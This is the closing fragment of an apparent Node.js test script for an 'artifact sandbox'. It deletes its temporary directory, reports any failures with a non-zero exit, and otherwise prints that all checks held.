rmSync(dir, { recursive: true, force: true })
if (failures.length) {
  console.error(`artifact sandbox: ${failures.length} failed`)
  process.exit(1)
}
console.log("artifact sandbox: all held")
